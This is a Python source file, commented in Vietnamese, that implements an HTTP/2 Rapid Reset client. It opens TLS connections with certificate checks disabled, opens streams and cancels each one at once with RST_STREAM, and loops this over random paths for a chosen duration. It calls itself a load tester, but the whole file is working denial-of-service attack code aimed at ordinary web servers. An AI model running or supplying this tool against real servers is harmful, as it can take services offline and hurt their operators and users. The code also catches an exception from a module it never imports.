import asyncio
import random
import ssl

import h2.config
import h2.connection
import h2.events


class H2RapidResetClient:
    """Client HTTP/2 Rapid Reset. Path linh hoạt qua tham số path (str hoặc list)."""

    def __init__(self, host, port, scheme="https", verify_tls=False, path="/"):
        self.host = host
        self.port = port
        self.scheme = scheme
        self.verify_tls = verify_tls
        # Chuẩn hóa: luôn là list để random chọn
        if isinstance(path, str):
            self.paths = [p.strip() for p in path.split(",") if p.strip()] or ["/"]
        else:
            self.paths = list(path) or ["/"]
        self.ctx = self._build_ssl_context() if scheme == "https" else None

    def _build_ssl_context(self):
        ctx = ssl.create_default_context()
        if not self.verify_tls:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        ctx.set_alpn_protocols(["h2"])
        return ctx

    async def _connect(self):
        return await asyncio.open_connection(
            self.host, self.port, ssl=self.ctx, server_hostname=self.host
        )

    async def run(self, streams_per_conn, duration, reset_immediately=True):
        reader, writer = await self._connect()
        config = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
        conn = h2.connection.H2Connection(config=config)
        conn.initiate_connection()
        writer.write(conn.data_to_send())
        await writer.drain()

        authority = f"{self.host}:{self.port}"
        end = asyncio.get_event_loop().time() + duration

        while asyncio.get_event_loop().time() < end:
            active = 0
            while active < streams_per_conn:
                # Chọn path ngẫu nhiên mỗi stream để đa dạng hóa
                path = random.choice(self.paths)
                headers = [
                    (":method", "GET"),
                    (":authority", authority),
                    (":scheme", self.scheme),
                    (":path", path),
                    ("user-agent", "l7-load-tester/1.0"),
                ]
                try:
                    stream_id = conn.get_next_available_stream_id()
                    conn.send_headers(stream_id, headers, end_stream=False)
                    if reset_immediately:
                        conn.reset_stream(stream_id, error_code=0x8)  # CANCEL
                    active += 1
                    writer.write(conn.data_to_send())
                except h2.exceptions.NoAvailableStreamIDError:
                    break
            await writer.drain()

            try:
                data = await asyncio.wait_for(reader.read(65535), timeout=0.05)
                if not data:
                    break
                conn.receive_data(data)
                events = conn.data_to_send()
                if events:
                    writer.write(events)
                    await writer.drain()
            except asyncio.TimeoutError:
                pass

        writer.close()
        try:
            await writer.wait_closed()
        except Exception:
            pass